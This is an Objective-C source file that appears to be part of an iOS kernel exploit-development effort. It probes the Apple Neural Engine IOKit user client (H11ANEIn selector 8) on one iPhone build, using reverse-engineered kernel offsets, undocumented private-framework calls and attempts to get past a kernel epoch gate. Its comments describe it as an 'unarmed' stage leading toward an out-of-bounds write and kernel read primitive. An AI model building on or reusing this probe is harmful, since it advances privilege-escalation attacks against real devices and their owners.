// P222AneInstReach.m — p222: iPhone12 (iPhone13,2 / 23F77 ONLY) Probe S0 from note 326 §6.1:
// Unarmed, zero-OOB, non-racing ANE_ProgramCreateInstance (H11ANEIn sel 8) reachability & stage mapper.
//
// Verified ABI on 23F77 (law 33 device + note 326 table 0x7cbfa30):
//   H11ANEIn types 1 and 4 IOServiceOpen kr=0 (device-proven law 33); sel 8 structIn=0x20, structOut=0,
//   scalarIn=0, scalarOut=0; wrapper 0x875887c maps paramsUaddr (size must == 0x35e18) and outUaddr
//   (size must == 0xac738) via IOMD, then calls device vt+0x568 -> IOCommandGate -> ANE_ProgramCreateInstance_gated
//   0x73adb8. Always passes structureOutput = NULL / size 0 (non-zero structOut returns 0x2c2 per law 33).
//   instanceParams layout (note 326 §7.1 verified):
//     +0x00 u64 base programHandle (+0x08 32B identifier when params+8 strnlen != 0)
//     +0x108 u32 procCount (<= 0x20 checked at 0x73ae00 else 0x2c2)
//     +0x110 + i*0x1ae8 proc name string; P+0x200 (params+0x310 + i*0x1ae8) u32 weightsCount (<5 checked at 0x73aecc)
//     P+0x550 weight[0] path string when weightsCount == 1
//     params+0x35e10 u32 secondary filter arg (set 0 to skip filter).
//   Oracle traps avoided:
//     - Program-not-found returns kr=0 WITHOUT touching outParams (0x73b6c8) -> out 0x41 sentinel change detects base-found.
//     - Base-found path memcpy's 0xac738 base struct into out at 0x73bc64 and writes new instance handle to out[0] and params[0]
//       BEFORE weight patchers at 0x73c1b0/0x73c234 -> out changed bytes + params[0] change prove instance-create stage reached.
//   All cases keep procCount/weightsCount IN-BOUNDS except two explicit entry-reject controls (procCount=0x21 -> 0x2c2 at entry;
//   weightsCount=5 -> 0x2c2 at entry) which return BEFORE any loop/allocation (verified 0x73ae00/0x73aecc). No P044/prewire, no OOB.
//   Per-case 15s worker timeout halting cleanly on timeout (leaves conns open on wedge). Cleanup: sel 6 ProgramDestroy on
//   distinctly changed instance handles only + unloadWithQoS on all Door B models. Kill p222_noarm.txt before once-latch/open;
//   strict SKU gate iPhone13,2/23F77; O_APPEND log; hasKread=NO always.

#import "P222AneInstReach.h"
#import "LabDeviceProfile.h"
#include <dispatch/dispatch.h>
#include <dlfcn.h>
#include <fcntl.h>
#include <mach/mach.h>
#include <mach/vm_map.h>
#include <objc/message.h>
#include <stdio.h>
#include <string.h>
#include <sys/sysctl.h>
#include <unistd.h>

typedef int (*p222_call_struct_t)(uint32_t, uint32_t, const void *, size_t, void *, size_t *);
typedef int (*p222_call_method_t)(uint32_t, uint32_t, const uint64_t *, uint32_t, const void *, size_t,
                                  uint64_t *, uint32_t *, void *, size_t *);
typedef int (*p222_open_t)(uint32_t, mach_port_t, uint32_t, uint32_t *);
typedef int (*p222_close_t)(uint32_t);
typedef CFMutableDictionaryRef (*p222_match_t)(const char *);
typedef uint32_t (*p222_get_svc_t)(mach_port_t, CFMutableDictionaryRef);

static p222_call_struct_t p222_cs;
static p222_call_method_t p222_cm;
static p222_open_t p222_open;
static p222_close_t p222_close;

static int p222_fd = -1;
static int p222_abort = 0;
static vm_address_t p222_params = 0, p222_out = 0;
static size_t p222_params_sz = 0, p222_out_sz = 0;

static void p222_log(NSString *fmt, ...) {
    if (p222_fd < 0) return;
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSData *d = [[s stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    if (!d.length) return;
    ssize_t w = write(p222_fd, d.bytes, d.length);
    (void)w;
    (void)fcntl(p222_fd, F_FULLFSYNC);
}

@interface P222CallBox : NSObject
@property (nonatomic, assign) uint32_t conn;
@property (nonatomic, assign) int useStructMethod;   // 1 = IOConnectCallStructMethod(out=NULL, outSize=NULL), 2 = outSize ptr to 0, 3 = IOConnectCallMethod
@property (nonatomic, assign) int kr;
@property (nonatomic, assign) size_t retOsz;
@end
@implementation P222CallBox
@end

static int p222_sel8_timed(uint32_t conn, int mode) {
    if (!conn || p222_abort) return (int)0xdead0000;
    uint8_t inb[0x20];
    uint64_t pu = (uint64_t)p222_params, ou = (uint64_t)p222_out, psz = 0x35e18ULL, osz64 = 0xac738ULL;
    memcpy(inb + 0, &pu, 8); memcpy(inb + 8, &psz, 8); memcpy(inb + 16, &ou, 8); memcpy(inb + 24, &osz64, 8);

    P222CallBox *box = [P222CallBox new];
    box.conn = conn; box.useStructMethod = mode;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    uint8_t *inCopy = (uint8_t *)malloc(sizeof(inb));
    memcpy(inCopy, inb, sizeof(inb));
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        if (mode == 1) {
            box.kr = p222_cs(box.conn, 8, inCopy, 0x20, NULL, NULL);
        } else if (mode == 2) {
            size_t z = 0;
            box.kr = p222_cs(box.conn, 8, inCopy, 0x20, NULL, &z);
            box.retOsz = z;
        } else {
            uint64_t sOutBuf[2] = {0, 0};
            uint32_t scOut = 0;
            size_t zOut = 0;
            box.kr = p222_cm(box.conn, 8, NULL, 0, inCopy, 0x20, sOutBuf, &scOut, NULL, &zOut);
        }
        free(inCopy);
        dispatch_semaphore_signal(sem);
    });
    long t = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 15LL * NSEC_PER_SEC));
    if (t != 0) {
        p222_abort = 1;
        p222_log(@"  sel8 TIMEOUT after 15s — setting abort flag, halting cases, leaving UC open for safety");
        return (int)0xffffffffu;
    }
    return box.kr;
}

static void p222_reset_params(void) {
    memset((void *)p222_params, 0, p222_params_sz);
    memset((void *)p222_out, 0x41, p222_out_sz);
}

static void p222_out_stats(int *non41Out, uint64_t *outFirstQword, uint64_t *p0After) {
    uint8_t *o = (uint8_t *)p222_out;
    int non41 = 0;
    for (size_t i = 0; i < (size_t)0xac738; i++) if (o[i] != 0x41) non41++;
    uint64_t oq = 0, p0 = 0;
    memcpy(&oq, o, 8);
    memcpy(&p0, (void *)p222_params, 8);
    *non41Out = non41; *outFirstQword = oq; *p0After = p0;
}

static void p222_run_labeled(uint32_t conn, NSString *label, uint64_t baseHandle, uint32_t procCount,
                             uint32_t weightsCount, const char *procName, const char *wpath, int tryCalibModes) {
    if (p222_abort) { p222_log(@"  [%@] SKIPPED after prior timeout", label); return; }
    p222_reset_params();
    uint64_t ph = baseHandle;
    memcpy((uint8_t *)p222_params, &ph, 8);                     // +0x00 base handle (params+8 stays zero -> handle lookup path)
    memcpy((uint8_t *)p222_params + 0x108, &procCount, 4);     // +0x108 procCount
    memcpy((uint8_t *)p222_params + 0x310, &weightsCount, 4);  // P+0x200 weightsCount for proc 0
    if (procName) {
        size_t cap = 0x1f0;
        strlcpy((char *)((uint8_t *)p222_params + 0x110), procName, cap);
    }
    if (wpath) strlcpy((char *)((uint8_t *)p222_params + 0x550), wpath, 0x3f0);
    uint32_t filt = 0;
    memcpy((uint8_t *)p222_params + 0x35e10, &filt, 4);

    int kr;
    if (tryCalibModes) {
        int kr1 = p222_sel8_timed(conn, 1);
        int kr2 = p222_abort ? (int)0xffffffffu : p222_sel8_timed(conn, 2);
        int kr3 = p222_abort ? (int)0xffffffffu : p222_sel8_timed(conn, 3);
        // Reset buffer sentinel after first 3 trials before reporting per-mode (only last mode out stats)
        p222_log(@"  [%@] call-convention probe: mode1(cs outSz=NULL) kr=0x%08x | mode2(cs &osz=0) kr=0x%08x | mode3(cm) kr=0x%08x",
                 label, (unsigned)kr1, (unsigned)kr2, (unsigned)kr3);
        return;
    }
    // Normal mode: use IOConnectCallStructMethod with &osz=0 (mode 2 — note 326 §6.1 convention)
    kr = p222_sel8_timed(conn, 2);
    int non41 = 0; uint64_t oq = 0, p0a = 0;
    p222_out_stats(&non41, &oq, &p0a);
    p222_log(@"  [%@] handle=0x%llx procN=%u wN=%u name='%s' wpath='%s' -> kr=0x%08x outNon41=%d out[0]=0x%llx params[0]after=0x%llx%@",
             label, (unsigned long long)baseHandle, procCount, weightsCount, procName ?: "(none)", wpath ?: "(none)",
             (unsigned)kr, non41, (unsigned long long)oq, (unsigned long long)p0a,
             non41 > 0 ? @" <OUT OVERWRITTEN = base-found/instance-alloc reached>" : @"");

    // Cleanup if an instance handle distinct from base handle appears and out was overwritten
    if (!p222_abort && non41 > 0 && p0a != 0 && p0a != baseHandle) {
        uint8_t din[0x10] = {0};
        memcpy(din, &p0a, 8);
        size_t z = 0;
        int dkr = p222_cs(conn, 6, din, sizeof(din), NULL, &z);
        p222_log(@"    -> cleanup sel6 ProgramDestroy(instanceHandle=0x%llx) kr=0x%08x", (unsigned long long)p0a, (unsigned)dkr);
    }
}

static void p222_load_and_test_base(uint32_t svc, uint32_t connT1, uint32_t connT4, const char *cname, id DescCls, id InMemCls) {
    // Build exact push_v10 make_case(2, two_unit_chain=False) 2-proc symbolic mutable net.plist (law 35 / summary proven on 23F77)
    NSDictionary *inSpec = @{@"InputName": @"in0", @"Name": @"in0", @"InputType": @"Float16",
                             @"InputWidth": @4, @"InputHeight": @1, @"InputChannels": @4,
                             @"InputDepth": @1, @"BatchSize": @1, @"InputInterleave": @1};
    NSDictionary *outSpec = @{@"OutputName": @"out0", @"Name": @"out0", @"Bottom": @"u0", @"BottomProducingUnitName": @"u0",
                              @"OutputType": @"Float16", @"OutputWidth": @4, @"OutputHeight": @1,
                              @"OutputChannels": @4, @"OutputDepth": @1, @"OutputBatchSize": @1, @"OutputInterleave": @1};
    NSDictionary *u0 = @{@"Name": @"u0", @"Type": @"Linear", @"Bottom": @[@"in0"],
                         @"Params": @{@"KernelType": @"Float16", @"KernelCoeffCount": @16, @"KernelOffset": @0,
                                      @"KernelMutable": @YES, @"KernelIndex": @0},
                         @"OutputType": @"Float16", @"OutputChannels": @4, @"InputChannels": @4};

    NSMutableDictionary *root = [NSMutableDictionary dictionaryWithDictionary:@{
        @"Version": @"1.0.5",
        @"Networks": @[@"net0", @"net1"],
        @"MutableWeights": @[@"mw_0.bin", @"mw_1.bin"],
        @"WeightFileProperties": @{@"mw_0.bin": @{@"Symbol": @"sym_0", @"Encrypted": @NO},
                                    @"mw_1.bin": @{@"Symbol": @"sym_1", @"Encrypted": @NO}},
        @"Inputs": @[@"in0"], @"in0": inSpec, @"Outputs": @[@"out0"], @"out0": outSpec
    }];

    NSMutableDictionary *weightsDict = [NSMutableDictionary dictionary];
    NSMutableArray *plistArr = [NSMutableArray array];
    for (int k = 0; k < 2; k++) {
        NSString *nn = [NSString stringWithFormat:@"net%d", k];
        NSString *wn = [NSString stringWithFormat:@"mw_%d.bin", k];
        NSString *sym = [NSString stringWithFormat:@"sym_%d", k];
        NSDictionary *nd = @{
            @"Inputs": @[@"in0"], @"Units": @[@"u0"], @"Outputs": @[@"out0"],
            @"out0": outSpec, @"u0": u0,   // NOTE: never include nd["in0"] key (critical map1 trap per push_v10)
            @"MutableWeights": @[wn], @"WeightFileProperties": @{wn: @{@"Symbol": sym, @"Encrypted": @NO}}
        };
        root[nn] = nd;
        uint8_t mw[1024]; memset(mw, 0, sizeof(mw));
        // 16 half floats at start (1.0 = 0x3c00) like push_v10
        for (int j = 0; j < 16; j++) { uint16_t h = (j < 4) ? 0x3c00 : 0; memcpy(mw + j*2, &h, 2); }
        mw[0] = (uint8_t)(0x3c00 >> 8); mw[1] = 0x3c;
        NSData *wd = [NSData dataWithBytes:mw length:sizeof(mw)];
        weightsDict[wn] = @{ wn: wd };

        NSMutableDictionary *il = [inSpec mutableCopy];
        il[@"OperationName"] = [NSString stringWithFormat:@"op%d", k];
        il[@"Name"] = @"u0";
        NSDictionary *olItem = @{@"Name": @"u0", @"OperationName": [NSString stringWithFormat:@"op%d", k], @"OutputName": @"out0"};
        [plistArr addObject:@{
            @"Name": [NSString stringWithFormat:@"p%d", k],
            @"OperationList": @[ @{@"OperationName": [NSString stringWithFormat:@"op%d", k], @"NetworkName": nn} ],
            @"InputList": @[il], @"OutputList": @[olItem]
        }];
    }
    root[@"ProcedureList"] = plistArr;

    NSData *netData = [NSPropertyListSerialization dataWithPropertyList:root format:NSPropertyListBinaryFormat_v1_0 options:0 error:nil];
    NSData *optData = [NSPropertyListSerialization dataWithPropertyList:@{} format:NSPropertyListXMLFormat_v1_0 options:0 error:nil];

    __block id inMem = nil;
    __block BOOL cok = NO, lok = NO;
    __block NSString *cErr = nil, *lErr = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @try {
            id desc = ((id (*)(id, SEL, id, id, id))objc_msgSend)(DescCls, NSSelectorFromString(@"modelWithNetworkDescription:weights:optionsPlist:"), netData, weightsDict, optData);
            inMem = desc ? ((id (*)(id, SEL, id))objc_msgSend)(InMemCls, NSSelectorFromString(@"inMemoryModelWithDescriptor:"), desc) : nil;
            if (inMem) {
                NSError *ce = nil;
                cok = ((BOOL (*)(id, SEL, unsigned long, id, NSError **))objc_msgSend)(inMem, NSSelectorFromString(@"compileWithQoS:options:error:"), 1ul, @{}, &ce);
                cErr = ce ? [ce description] : nil;
                if (cok) {
                    NSError *le = nil;
                    lok = ((BOOL (*)(id, SEL, unsigned long, id, NSError **))objc_msgSend)(inMem, NSSelectorFromString(@"loadWithQoS:options:error:"), 1ul, @{}, &le);
                    lErr = le ? [le description] : nil;
                }
            }
        } @catch (NSException *e) {
            lErr = [NSString stringWithFormat:@"exc: %@", e.reason ?: @"?"];
        }
        dispatch_semaphore_signal(sem);
    });
    long wres = dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 30LL * NSEC_PER_SEC));
    if (wres != 0) {
        p222_log(@"[%s] Door B compile/load timed out after 30s — aborting remaining probe to avoid wedged aned pileup", cname);
        p222_abort = 1;
        return;
    }
    uint64_t h = 0;
    if (inMem && [inMem respondsToSelector:NSSelectorFromString(@"programHandle")])
        h = ((uint64_t (*)(id, SEL))objc_msgSend)(inMem, NSSelectorFromString(@"programHandle"));
    p222_log(@"[%s] Door B symbolic mutable base compile=%d load=%d programHandle=0x%llx cErr=%@ lErr=%@",
             cname, (int)cok, (int)lok, (unsigned long long)h, cErr ?: @"nil", lErr ?: @"nil");

    if (lok && h) {
        // Log modelAttributes keys and identifier candidates to aid future identifier-based lookup
        NSDictionary *mAttrs = nil;
        @try { mAttrs = [inMem valueForKey:@"modelAttributes"]; } @catch (__unused NSException *e) { mAttrs = nil; }
        NSDictionary *anef = [mAttrs[@"ANEFModelDescription"] isKindOfClass:[NSDictionary class]] ? mAttrs[@"ANEFModelDescription"] : nil;
        id pmap = anef[@"kANEFModelProcedureNameToIDMapKey"];
        p222_log(@"[%s] procMap=%@ | mAttrs keys=%@ | anef keys=%@", cname, pmap ?: @"nil",
                 mAttrs ? [[mAttrs allKeys] sortedArrayUsingSelector:@selector(compare:)] : @[],
                 anef ? [[anef allKeys] sortedArrayUsingSelector:@selector(compare:)] : @[]);

        NSMutableArray<NSString *> *names = [NSMutableArray arrayWithArray:@[@"p0", @"net0", @"net"]];
        if ([pmap isKindOfClass:[NSDictionary class]]) {
            for (id k in [(NSDictionary *)pmap allKeys]) {
                if ([k isKindOfClass:[NSString class]] && ![names containsObject:k]) [names addObject:k];
            }
        }

        // Epoch sync sweep: sel 0 ANE_DeviceOpen syncs [client+0xc0] = currentEpoch ONLY when inner vt+0x558
        // DeviceOpen_gated (0x8736620) returns 0. Its sin+0 qword is looked up via 0x734cec as programHandle
        // (0x7366c8 ldr x25,[sin]; 0x736864 bl 0x734cec). Sync proof = sel8 procCount=0x21 control flips from
        // 0xe00002ee to non-0x2ee (expect 0x2c2 from 0x73ae00 entry check).
        NSMutableArray<NSNumber *> *extraConns = [NSMutableArray array];
        for (int i = 0; i < 6; i++) {
            uint32_t ec = 0;
            int ekr = p222_open(svc, mach_task_self(), 1, &ec);
            p222_log(@"  extra fresh H11ANEIn t1 conn #%d: open kr=0x%x c=0x%x", i, (unsigned)ekr, ec);
            if (ekr == 0 && ec) [extraConns addObject:@(ec)];
        }

        NSMutableArray<NSNumber *> *connsToTry = [NSMutableArray arrayWithArray:@[@(connT1), @(connT4)]];
        [connsToTry addObjectsFromArray:extraConns];

        int syncedRan = 0;
        for (NSUInteger ci = 0; ci < connsToTry.count && !p222_abort; ci++) {
            uint32_t conn = [connsToTry[ci] unsignedIntValue];
            if (!conn) continue;
            p222_log(@"-- epoch sync trial on conn 0x%x (sel0 DeviceOpen sin+0=programHandle 0x%llx) --", conn, (unsigned long long)h);
            for (int attempt = 0; attempt < 3 && !p222_abort; attempt++) {
                uint8_t din[0x68]; uint8_t dout[0x68];
                memset(din, 0, sizeof(din)); memset(dout, 0xAA, sizeof(dout));
                memcpy(din, &h, 8);
                size_t osz = sizeof(dout);
                int krDO = p222_cs(conn, 0, din, sizeof(din), dout, &osz);
                // immediate C1 probe on same conn
                p222_reset_params();
                uint32_t pc = 0x21; memcpy((uint8_t *)p222_params + 0x108, &pc, 4);
                int krC1 = p222_sel8_timed(conn, 2);
                p222_log(@"    attempt %d: DeviceOpen kr=0x%08x osz=%lu -> sel8 C1(procN=0x21) kr=0x%08x %s",
                         attempt, (unsigned)krDO, (unsigned long)osz, (unsigned)krC1,
                         (uint32_t)krC1 != 0xe00002eeu ? "<PAST EPOCH GATE!>" : "(still epoch gate 0x2ee)");
                if (p222_abort) break;
                if ((uint32_t)krC1 != 0xe00002eeu) {
                    syncedRan++;
                    // Run full matrix IMMEDIATELY on this epoch-synced connection before any ANE sleep advances epoch
                    p222_run_labeled(conn, @"synced C1 procN=0x21 confirm", h, 0x21, 0, NULL, NULL, 0);
                    p222_run_labeled(conn, @"synced C2 wN=5 confirm", h, 1, 5, NULL, NULL, 0);
                    p222_run_labeled(conn, @"synced wrong-proc wN=0", h, 1, 0, "no_such_proc", NULL, 0);
                    int lim = (int)MIN((NSUInteger)names.count, (NSUInteger)6);
                    for (int ni = 0; ni < lim && !p222_abort; ni++) {
                        NSString *nm = names[ni];
                        NSString *lbl = [NSString stringWithFormat:@"synced name='%@' wN=0", nm];
                        p222_run_labeled(conn, lbl, h, 1, 0, nm.UTF8String, NULL, 0);
                    }
                    if (!p222_abort)
                        p222_run_labeled(conn, @"synced wN=1 nonexist .bin", h, 1, 1, names.firstObject.UTF8String, "/nonexistent_p222.bin", 0);
                    break;   // done with this connection; try other conns to confirm cross-conn reproducibility
                }
            }
        }
        p222_log(@"[%s] epoch-sync summary: %d connection(s) reached past 0x2ee epoch gate.", cname, syncedRan);

        // Close extra fresh conns cleanly (leave them open if abort/wedge)
        if (!p222_abort) {
            for (NSNumber *nc in extraConns) {
                uint32_t cc = [nc unsignedIntValue];
                if (cc) p222_close(cc);
            }
        } else {
            extraConns = [NSMutableArray array];   // keep ports open on wedge (intentional small leak until force-quit)
        }
    }

    // Clean unload of base model
    if (inMem) {
        @try {
            NSError *ue = nil;
            BOOL uok = ((BOOL (*)(id, SEL, unsigned long, NSError **))objc_msgSend)(inMem, NSSelectorFromString(@"unloadWithQoS:error:"), 1ul, &ue);
            p222_log(@"[%s] base unloadWithQoS ok=%d err=%@", cname, (int)uok, ue ? [ue description] : @"nil");
        } @catch (NSException *e) {
            p222_log(@"[%s] unload exception %@", cname, e.reason ?: @"?");
        }
    }
}

@implementation P222AneInstReach

+ (NSString *)tap {
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    NSFileManager *fm = NSFileManager.defaultManager;
    if ([fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p222_noarm.txt"]]) {
        return @"p222 KILLED by Documents/p222_noarm.txt (before log open). hasKread=NO";
    }
    static int s_p222_once = 0;
    if (s_p222_once) return @"p222 already ran in this process — force-quit before re-run (log NOT wiped). hasKread=NO";
    s_p222_once = 1;

    NSString *gate = [LabDeviceProfile stopUnlessA14_23F77:@"p222"];
    if (gate) return gate;

    char osv[32] = "?", machn[64] = "?";
    size_t lo = sizeof(osv), lm = sizeof(machn);
    sysctlbyname("kern.osversion", osv, &lo, NULL, 0);
    sysctlbyname("hw.machine", machn, &lm, NULL, 0);

    p222_fd = open([[docs stringByAppendingPathComponent:@"p222_ane_inst_reach_log.txt"] UTF8String],
                   O_CREAT | O_APPEND | O_WRONLY, 0644);
    if (p222_fd < 0) return @"p222 log open failed. hasKread=NO";
    p222_log(@"=== P222 Probe S0 ANE_ProgramCreateInstance sel8 unarmed stage mapper (note 326 Candidate 1 ladder stage 0) ===");
    p222_log(@"IDENT device=%s os=%s hasKread=NO (zero OOB, non-racing, in-bounds fields except 2 entry-reject controls)", machn, osv);

    void *hI = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW | RTLD_LOCAL);
    p222_cs = (p222_call_struct_t)dlsym(hI, "IOConnectCallStructMethod");
    p222_cm = (p222_call_method_t)dlsym(hI, "IOConnectCallMethod");
    p222_open = (p222_open_t)dlsym(hI, "IOServiceOpen");
    p222_close = (p222_close_t)dlsym(hI, "IOServiceClose");
    p222_close_t p_rel = (p222_close_t)dlsym(hI, "IOObjectRelease");
    p222_match_t p_match = (p222_match_t)dlsym(hI, "IOServiceMatching");
    p222_get_svc_t p_get = (p222_get_svc_t)dlsym(hI, "IOServiceGetMatchingService");

    // Page-aligned vm_allocate buffers sized to exact required sizes (0x35e18 params, 0xac738 out)
    size_t pszPage = (size_t)vm_page_size;
    p222_params_sz = ((0x35e18u + pszPage - 1) / pszPage) * pszPage;
    p222_out_sz = ((0xac738u + pszPage - 1) / pszPage) * pszPage;
    if (vm_allocate(mach_task_self(), &p222_params, (vm_size_t)p222_params_sz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS ||
        vm_allocate(mach_task_self(), &p222_out, (vm_size_t)p222_out_sz, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
        p222_log(@"vm_allocate failed — abort. hasKread=NO");
        if (p222_params) vm_deallocate(mach_task_self(), p222_params, (vm_size_t)p222_params_sz);
        if (p222_out) vm_deallocate(mach_task_self(), p222_out, (vm_size_t)p222_out_sz);
        close(p222_fd); p222_fd = -1;
        return @"p222 vm_allocate failed. hasKread=NO";
    }
    p222_log(@"Allocated page-aligned params=%p (%zuB, need 0x35e18) out=%p (%zuB, need 0xac738)",
             (void *)p222_params, p222_params_sz, (void *)p222_out, p222_out_sz);

    uint32_t svc = p_get ? p_get(0, p_match("H11ANEIn")) : 0;
    if (!svc && p_get) svc = p_get(mach_task_self(), p_match("H11ANEIn"));
    uint32_t t1 = 0, t4 = 0;
    int krO1 = p222_open && svc ? p222_open(svc, mach_task_self(), 1, &t1) : -1;
    int krO4 = p222_open && svc ? p222_open(svc, mach_task_self(), 4, &t4) : -1;
    p222_log(@"H11ANEIn svc=0x%x opens: type1 kr=0x%08x c=0x%x | type4 kr=0x%08x c=0x%x", (unsigned)svc, (unsigned)krO1, (unsigned)t1, (unsigned)krO4, (unsigned)t4);

    if (t1) {
        // Stage A: entry-gate and call-convention self-calibration (no model needed)
        p222_run_labeled(t1, @"calib all-zero params (law33 ref)", 0, 0, 0, NULL, NULL, 1);
        p222_run_labeled(t1, @"C1 procCount=0x21 entry reject", 0, 0x21, 0, NULL, NULL, 0);
        p222_run_labeled(t1, @"C2 wN=5 entry reject", 0, 1, 5, NULL, NULL, 0);
        p222_run_labeled(t1, @"C4 bogus handle 0xdeadbeef handle-lookup path", 0xdeadbeefULL, 1, 0, NULL, NULL, 0);
        p222_run_labeled(t1, @"C4b handle 0 lookup path", 0, 1, 0, NULL, NULL, 0);
        if (t4 && !p222_abort) {
            p222_log(@"-- repeating entry controls on H11ANEIn type 4 to confirm parity --");
            p222_run_labeled(t4, @"t4 C1 procCount=0x21", 0, 0x21, 0, NULL, NULL, 0);
            p222_run_labeled(t4, @"t4 bogus handle 0xdeadbeef", 0xdeadbeefULL, 1, 0, NULL, NULL, 0);
        }
        // Also identifier-path not-found check (params+8 nonzero byte) on t1
        if (!p222_abort) {
            p222_reset_params();
            uint32_t pc = 1; memcpy((uint8_t *)p222_params + 0x108, &pc, 4);
            ((uint8_t *)p222_params)[8] = 0x7f;   // nonzero -> identifier lookup path strnlen != 0
            int krId = p222_sel8_timed(t1, 2);
            int non41 = 0; uint64_t oq = 0, p0a = 0;
            p222_out_stats(&non41, &oq, &p0a);
            p222_log(@"  [C3 identifier-path bogus baseModelIdentifier] kr=0x%08x outNon41=%d (expect kr=0 outNon41=0 on not-found)", (unsigned)krId, non41);
        }
    } else {
        p222_log(@"H11ANEIn type 1 did not open — skipping raw sel8 stages");
    }

    // Stage B: real Door B symbolic mutable 2-proc base model loaded via aned + sel8 cross-session lookup
    dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine", RTLD_NOW | RTLD_LOCAL);
    Class DescCls = NSClassFromString(@"_ANEInMemoryModelDescriptor");
    Class InMemCls = NSClassFromString(@"_ANEInMemoryModel");
    p222_log(@"Door B classes DescCls=%@ InMemCls=%@", DescCls ?: (id)@"nil", InMemCls ?: (id)@"nil");
    if (DescCls && InMemCls && t1 && !p222_abort) {
        p222_load_and_test_base(svc, t1, t4, "mp2_sym", DescCls, InMemCls);
    }

    p222_log(@"DONE p222 unarmed S0. Next (note 326): map initInfo stream bytes into x25 fields -> Phase A in-bounds 0x7bc89c reachability (before any armed Phase B canary OOB). hasKread=NO.");
    if (p222_params) vm_deallocate(mach_task_self(), p222_params, (vm_size_t)p222_params_sz);
    if (p222_out) vm_deallocate(mach_task_self(), p222_out, (vm_size_t)p222_out_sz);
    if (t1 && !p222_abort) p222_close(t1);
    if (t4 && !p222_abort) p222_close(t4);
    if (svc && p_rel) p_rel(svc);
    close(p222_fd); p222_fd = -1;
    return [NSString stringWithFormat:@"p222 S0 stage mapper done (t1 open kr=0x%x, t4 kr=0x%x). hasKread=NO. Log p222_ane_inst_reach_log.txt", krO1, krO4];
}

@end
